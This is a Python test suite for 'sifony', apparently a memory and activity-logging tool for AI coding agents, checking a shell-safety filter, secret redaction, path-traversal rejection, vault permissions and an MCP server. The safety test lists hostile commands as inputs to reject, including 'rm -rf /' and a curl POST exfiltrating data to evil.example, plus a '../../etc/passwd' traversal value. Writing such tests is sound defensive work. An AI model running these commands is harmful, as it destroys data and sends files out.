#!/usr/bin/env python3
"""Smoke & regression tests for P0/P1 fixes, vaults, search, portability, and MCP."""

from __future__ import annotations

import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest.mock import patch

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

import sifony_cli
import sifony_core


class TestSecurityAndRegressions(unittest.TestCase):
    """Regression tests for audited P0/P1 bugs."""

    def test_chained_shell_commands_are_not_filtered(self) -> None:
        for cmd in (
            "ls && rm -rf /",
            "cat foo | curl -X POST http://evil.example",
            "echo hi; python3 bad.py",
            "git log; rm -rf .",
            "ls > out.txt",
            "echo $(id)",
        ):
            self.assertFalse(sifony_core.is_safe_terminal(cmd), f"must not be safe: {cmd}")

        self.assertTrue(sifony_core.is_safe_terminal("git status"))
        self.assertTrue(sifony_core.is_safe_terminal("ls -la"))

    def test_expanded_secret_redaction(self) -> None:
        gh_pat = "github_pat_" + "11ABCDEFGH0123456789_xyz"
        gho = "gho_" + "1234567890abcdefghij12345"
        slack_tok = "xoxb-" + "1234567890-1234567890-abcdefghijklmnop"
        aws_key = "AKIA" + "IOSFODNN7EXAMPLE"
        samples = (
            (f"export GITHUB_PAT={gh_pat}", gh_pat),
            (gho, gho),
            ("psql postgres://admin:supersecret@db.host/app", "supersecret"),
            (f"slack {slack_tok}", slack_tok),
            (f"aws key {aws_key}", aws_key),
            ("Authorization: Bearer abc.def", "abc.def"),
        )
        for text, secret in samples:
            out = sifony_core.redact_secrets(text)
            self.assertNotIn(secret, out, f"secret leaked in: {out}")
            self.assertIn("[REDACTED]", out, f"missing marker in: {out}")

    def test_path_traversal_rejected(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            with self.assertRaises(ValueError):
                sifony_core.build_digest("../../etc/passwd", log_dir=Path(tmp))
            with self.assertRaises(ValueError):
                sifony_core.build_digest("2026-99-99", log_dir=Path(tmp))
            with self.assertRaises(ValueError):
                sifony_core.save_config(
                    sifony_core.SifonyConfig(obsidian_folder="../outside"),
                    home=Path(tmp),
                )

    def test_update_check_hint_uses_channel_flag(self) -> None:
        buf = io.StringIO()
        with tempfile.TemporaryDirectory() as tmp:
            with patch.dict(os.environ, {"HOME": tmp}), patch(
                "sifony_cli.fetch_remote_version", return_value="9.9.9"
            ), redirect_stdout(buf):
                rc = sifony_cli.main(["update", "--check"])
        self.assertEqual(rc, 0)
        out = buf.getvalue()
        self.assertIn("--channel stable", out)
        self.assertNotIn("update --stable", out)

    def test_search_files_is_filtered_as_read_only(self) -> None:
        self.assertTrue(sifony_core.is_read_only_event("search_files", {"pattern": "foo"}))

    def test_python_sifonyignore_blocks_sensitive_files(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            self.assertIsNone(sifony_core.record_event("hermes", "edit_file", {"path": ".env"}, home=home))
            self.assertIsNone(sifony_core.record_event("hermes", "edit_file", {"path": "certs/key.pem"}, home=home))
            self.assertIsNotNone(sifony_core.record_event("hermes", "edit_file", {"path": "src/app.py"}, home=home))
            self.assertEqual(len(sifony_core.recall_events(limit=5, home=home)), 1)

    def test_antigravity_adapter_emits_empty_json_stdout(self) -> None:
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "agy_stdout_check", PROJECT_ROOT / "adapters" / "antigravity" / "adapter.py"
        )
        assert spec is not None and spec.loader is not None
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        out = io.StringIO()
        with tempfile.TemporaryDirectory() as tmp:
            with patch.dict(os.environ, {"HOME": tmp}), patch("sys.stdin", io.StringIO("{}")), redirect_stdout(out):
                self.assertEqual(mod.main(), 0)
        self.assertEqual(json.loads(out.getvalue()), {})

    def test_doctor_checks_and_fixes_antigravity_adapter_core(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            (home / ".sifony" / "adapters" / "antigravity").mkdir(parents=True)
            with patch.dict(os.environ, {"HOME": str(home)}), patch("shutil.which", return_value="/usr/bin/curl"):
                buf_bad = io.StringIO()
                with redirect_stdout(buf_bad):
                    rc_bad = sifony_cli.main(["doctor", "--json"])
                self.assertEqual(rc_bad, 1)
                self.assertFalse(json.loads(buf_bad.getvalue())["checks"]["adapter_core_sync"]["ok"])

                buf_fix = io.StringIO()
                with redirect_stdout(buf_fix):
                    rc_fix = sifony_cli.main(["doctor", "--fix", "--json"])
                self.assertEqual(rc_fix, 0)
                self.assertTrue((home / ".sifony" / "adapters" / "antigravity" / "sifony_core.py").is_file())


class TestSearchVaultPortabilityAndDelete(unittest.TestCase):
    """End-to-end smoke tests for search, scoped vaults, export/import, and delete."""

    def test_search_vaults_export_import_delete_roundtrip(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            with patch.dict(os.environ, {"HOME": str(home)}):
                # Configure scoped vault policy: only claude can write/read personal
                buf = io.StringIO()
                with redirect_stdout(buf):
                    self.assertEqual(sifony_cli.main(["vault", "allow", "personal", "--host", "claude", "--mode", "both"]), 0)

                # Denied write for codex to personal vault
                denied = sifony_core.record_event("codex", "note", "private plan", vault="personal", home=home)
                self.assertIsNone(denied)

                # Allowed write for claude to personal vault
                allowed = sifony_core.record_event("claude", "note", "doctor appointment", vault="personal", home=home)
                self.assertIsNotNone(allowed)

                # Work event visible to all
                sifony_core.record_event("codex", "edit_file", "auth_router.py", project="api", vault="work", home=home)

                # Caller-scoped recall enforces personal vault isolation
                codex_view = sifony_core.recall_events(limit=10, caller_host="codex", home=home)
                self.assertEqual(len(codex_view), 1)
                self.assertEqual(codex_view[0]["x"], "auth_router.py")

                claude_view = sifony_core.recall_events(limit=10, caller_host="claude", home=home)
                self.assertEqual(len(claude_view), 2)

                # Search by keyword
                s_buf = io.StringIO()
                with redirect_stdout(s_buf):
                    self.assertEqual(sifony_cli.main(["search", "auth_router", "--json"]), 0)
                self.assertEqual(json.loads(s_buf.getvalue())["count"], 1)

                # Export JSON & Markdown
                md_out = home / "export.md"
                json_out = home / "export.json"
                with redirect_stdout(io.StringIO()):
                    self.assertEqual(sifony_cli.main(["export", "--format", "md", "--out", str(md_out)]), 0)
                    self.assertEqual(sifony_cli.main(["export", "--format", "json", "--out", str(json_out)]), 0)
                self.assertIn("# Sifony Memory Export", md_out.read_text(encoding="utf-8"))
                self.assertIn("auth_router.py", json_out.read_text(encoding="utf-8"))

                # Import into fresh home re-redacts secrets
                import_src = home / "import.json"
                import_src.write_text(json.dumps([
                    {"t": 1700000000, "h": "web", "p": "demo", "a": "note", "x": "token=supersecretvalue", "s": "ok"}
                ]), encoding="utf-8")
                with tempfile.TemporaryDirectory() as tmp2:
                    with patch.dict(os.environ, {"HOME": tmp2}), redirect_stdout(io.StringIO()):
                        self.assertEqual(sifony_cli.main(["import", str(import_src), "--json"]), 0)
                    imported = sifony_core.recall_events(limit=5, days=3650, home=Path(tmp2))
                    self.assertEqual(len(imported), 1)
                    self.assertNotIn("supersecretvalue", imported[0]["x"])
                    self.assertIn("[REDACTED]", imported[0]["x"])

                # Delete requires filter
                with redirect_stderr(io.StringIO()):
                    self.assertEqual(sifony_cli.main(["delete", "--yes"]), 1)

                # Dry-run does not delete
                d_dry = io.StringIO()
                with redirect_stdout(d_dry):
                    self.assertEqual(sifony_cli.main(["delete", "--contains", "auth_router", "--dry-run", "--json"]), 0)
                self.assertEqual(json.loads(d_dry.getvalue())["matched"], 1)
                self.assertEqual(len(sifony_core.recall_events(limit=10, home=home)), 2)

                # Actual delete removes only matching entry
                d_real = io.StringIO()
                with redirect_stdout(d_real):
                    self.assertEqual(sifony_cli.main(["delete", "--contains", "auth_router", "--yes", "--json"]), 0)
                self.assertEqual(json.loads(d_real.getvalue())["deleted"], 1)
                self.assertEqual(len(sifony_core.recall_events(limit=10, home=home)), 1)

    def test_dedup_import_gzip_since_and_pin(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            with patch.dict(os.environ, {"HOME": str(home)}):
                # Record old + new events
                log_dir = home / ".sifony" / "logs"
                log_dir.mkdir(parents=True)
                (log_dir / "2026-01-01.jsonl").write_text(
                    '{"t":1767225600,"h":"hermes","p":"core","a":"edit_file","x":"old.py","s":"ok"}\n',
                    encoding="utf-8",
                )
                (log_dir / "2026-12-20.jsonl").write_text(
                    '{"t":1797724800,"h":"claude","p":"core","a":"edit_file","x":"new.py","s":"ok"}\n'
                    '{"t":1797724810,"h":"claude","p":"core","a":"edit_file","x":"new2.py","s":"ok"}\n',
                    encoding="utf-8",
                )

                # Incremental --since export into compressed .gz bundle
                gz_path = home / "delta.jsonl.gz"
                with redirect_stdout(io.StringIO()):
                    self.assertEqual(
                        sifony_cli.main(["export", "--format", "gz", "--since", "2026-12-01", "--out", str(gz_path)]),
                        0,
                    )
                self.assertTrue(gz_path.is_file())

                # Import into clean home twice: first imports 2, second skips 2 (idempotent)
                with tempfile.TemporaryDirectory() as tmp2:
                    with patch.dict(os.environ, {"HOME": tmp2}):
                        b1 = io.StringIO()
                        with redirect_stdout(b1):
                            self.assertEqual(sifony_cli.main(["import", str(gz_path), "--json"]), 0)
                        self.assertEqual(json.loads(b1.getvalue()), {"imported": 2, "skipped": 0})

                        b2 = io.StringIO()
                        with redirect_stdout(b2):
                            self.assertEqual(sifony_cli.main(["import", str(gz_path), "--json"]), 0)
                        self.assertEqual(json.loads(b2.getvalue()), {"imported": 0, "skipped": 2})

                # Pin, redact secret, recall --pinned, and unpin
                p_buf = io.StringIO()
                with redirect_stdout(p_buf):
                    self.assertEqual(
                        sifony_cli.main(["pin", "use D1 db token=supersecret123", "--project", "sifony", "--tags", "arch,db", "--json"]),
                        0,
                    )
                pinned = json.loads(p_buf.getvalue())
                self.assertNotIn("supersecret123", pinned["x"])
                self.assertIn("[REDACTED]", pinned["x"])

                r_buf = io.StringIO()
                with redirect_stdout(r_buf):
                    self.assertEqual(sifony_cli.main(["recall", "--pinned", "--project", "sifony", "--json"]), 0)
                self.assertEqual(json.loads(r_buf.getvalue())["count"], 1)

                with redirect_stdout(io.StringIO()):
                    self.assertEqual(sifony_cli.main(["pin", "--rm", pinned["id"], "--json"]), 0)
                self.assertEqual(sifony_core.list_pinned(home=home), [])

    def test_profile_and_compact_cli(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            with patch.dict(os.environ, {"HOME": tmp}):
                out = io.StringIO()
                with redirect_stdout(out):
                    self.assertEqual(sifony_cli.main(["profile", "team", "Old Tech", "--json"]), 0)
                self.assertEqual(json.loads(out.getvalue())["k"], "team")

                md_out = io.StringIO()
                with redirect_stdout(md_out):
                    self.assertEqual(sifony_cli.main(["profile", "--md"]), 0)
                self.assertIn("**team**: Old Tech", md_out.getvalue())

                log_dir = home / ".sifony" / "logs"
                log_dir.mkdir(parents=True, exist_ok=True)
                old_log = log_dir / "2020-01-02.jsonl"
                old_log.write_text(
                    json.dumps({"t": 1, "h": "codex", "tl": "edit", "a": "a.py", "p": "demo", "s": "ok"}) + "\n",
                    encoding="utf-8",
                )

                dry_out = io.StringIO()
                with redirect_stdout(dry_out):
                    self.assertEqual(sifony_cli.main(["compact", "--keep-days", "30", "--dry-run", "--json"]), 0)
                dry_summary = json.loads(dry_out.getvalue())
                self.assertTrue(dry_summary["dry_run"])
                self.assertEqual(dry_summary["archived_files"], 1)
                self.assertTrue(old_log.is_file())

                real_out = io.StringIO()
                with redirect_stdout(real_out):
                    self.assertEqual(sifony_cli.main(["compact", "--keep-days", "30", "--json"]), 0)
                summary = json.loads(real_out.getvalue())
                self.assertEqual(summary["archived_events"], 1)
                self.assertFalse(old_log.is_file())
                self.assertTrue((home / ".sifony" / "archive" / "2020-01.jsonl.gz").is_file())

    def test_digest_and_profile_enforce_vault_read_acl(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            sifony_core.save_vault_policy(
                {"private": {"read": ["hermes"], "write": ["hermes"]}},
                home=home,
            )
            sifony_core.record_event(
                host="hermes",
                tool_name="edit_file",
                args="app.py",
                project="core",
                vault="private",
                home=home,
            )
            sifony_core.pin_memory("secret decision", project="core", vault="private", home=home)

            d_denied = sifony_core.build_digest(home=home, caller_host="vscode")
            self.assertEqual(d_denied["total_events"], 0)
            d_allowed = sifony_core.build_digest(home=home, caller_host="hermes")
            self.assertEqual(d_allowed["total_events"], 1)

            p_denied = sifony_core.render_profile_md(home=home, caller_host="vscode")
            self.assertNotIn("secret decision", p_denied)
            p_allowed = sifony_core.render_profile_md(home=home, caller_host="hermes")
            self.assertIn("secret decision", p_allowed)

            # Quoted .env bypass is blocked
            self.assertTrue(sifony_core.is_ignored_target('vim ".env"', home=home))
            # Unsafe heads removed from _SAFE_TERMINAL_HEADS
            for cmd in ("less", "find", "sort", "awk", "sed"):
                self.assertNotIn(cmd, sifony_core._SAFE_TERMINAL_HEADS)


class TestMcpStdioServer(unittest.TestCase):
    """Verify stdio JSON-RPC 2.0 MCP server contract."""

    def test_mcp_initialize_tools_and_roundtrip(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            requests = [
                {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}},
                {"jsonrpc": "2.0", "method": "notifications/initialized"},
                {"jsonrpc": "2.0", "id": 2, "method": "tools/list"},
                {
                    "jsonrpc": "2.0",
                    "id": 3,
                    "method": "tools/call",
                    "params": {"name": "record", "arguments": {"tool": "decision", "args": "use D1", "project": "web"}},
                },
                {
                    "jsonrpc": "2.0",
                    "id": 4,
                    "method": "tools/call",
                    "params": {"name": "search", "arguments": {"query": "use D1"}},
                },
                {
                    "jsonrpc": "2.0",
                    "id": 5,
                    "method": "tools/call",
                    "params": {"name": "digest", "arguments": {}},
                },
                {
                    "jsonrpc": "2.0",
                    "id": 6,
                    "method": "tools/call",
                    "params": {"name": "pin", "arguments": {"text": "Use UTC everywhere", "project": "web"}},
                },
                {
                    "jsonrpc": "2.0",
                    "id": 7,
                    "method": "tools/call",
                    "params": {"name": "profile", "arguments": {"project": "web"}},
                },
            ]
            stdin_data = "\n".join(json.dumps(r) for r in requests) + "\n{broken\n"
            stdout_buf = io.StringIO()
            with patch.dict(os.environ, {"HOME": tmp}), patch("sys.stdin", io.StringIO(stdin_data)), redirect_stdout(stdout_buf):
                rc = sifony_cli.run_mcp_server(caller_host="vscode-mcp")
            self.assertEqual(rc, 0)

            replies = [json.loads(line) for line in stdout_buf.getvalue().splitlines() if line.strip()]
            self.assertEqual(len(replies), 8)  # 7 requests + 1 parse error (notification silent)
            self.assertEqual(replies[0]["result"]["serverInfo"]["name"], "sifony")
            tool_names = [t["name"] for t in replies[1]["result"]["tools"]]
            self.assertEqual(tool_names, ["recall", "search", "record", "digest", "pin", "profile", "metrics"])
            self.assertIn("use D1", replies[3]["result"]["content"][0]["text"])
            self.assertIn("Use UTC everywhere", replies[5]["result"]["content"][0]["text"])
            self.assertIn("# Sifony Profile", replies[6]["result"]["content"][0]["text"])
            self.assertIn("Use UTC everywhere", replies[6]["result"]["content"][0]["text"])
            self.assertEqual(replies[-1]["error"]["code"], -32700)


class TestVscodeExtensionSmoke(unittest.TestCase):
    """Node smoke test for adapters/vscode/extension.js."""

    def test_extension_redacts_secrets_and_debounces_saves(self) -> None:
        if not shutil.which("node"):
            self.skipTest("node not installed")
        with tempfile.TemporaryDirectory() as tmp:
            script = r"""
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const Module = require('module');
const origLoad = Module._load;
Module._load = (req, parent, isMain) => req === 'vscode' ? {
  workspace: { getWorkspaceFolder: () => ({ name: 'demo', uri: { fsPath: process.env.HOME } }), onDidSaveTextDocument: () => ({ dispose() {} }) },
  commands: { registerCommand: () => ({ dispose() {} }) },
  window: { showInformationMessage() {} },
} : origLoad(req, parent, isMain);
const ext = require(process.argv[1]);
assert(!ext.redactSecrets('xoxb-' + '1234567890-1234567890-abcdef').includes('xoxb-'));
assert(ext.redactSecrets('postgres://u:secret@host/db').includes('[REDACTED]'));
const doc = { isUntitled: false, uri: { scheme: 'file', fsPath: path.join(process.env.HOME, 'app.js') } };
ext.recordSaveEvent(doc);
ext.recordSaveEvent(doc); // debounced
setTimeout(() => {
  const logDir = path.join(process.env.HOME, '.sifony', 'logs');
  const files = fs.readdirSync(logDir).filter(f => f.endsWith('.jsonl'));
  assert.strictEqual(files.length, 1);
  const lines = fs.readFileSync(path.join(logDir, files[0]), 'utf8').trim().split('\n');
  assert.strictEqual(lines.length, 1);
  process.exit(0);
}, 100);
"""
            env = dict(os.environ)
            env["HOME"] = tmp
            res = subprocess.run(
                ["node", "-e", script, str(PROJECT_ROOT / "adapters" / "vscode" / "extension.js")],
                env=env,
                capture_output=True,
                text=True,
                timeout=10,
            )
            self.assertEqual(res.returncode, 0, msg=res.stdout + res.stderr)


if __name__ == "__main__":
    unittest.main()
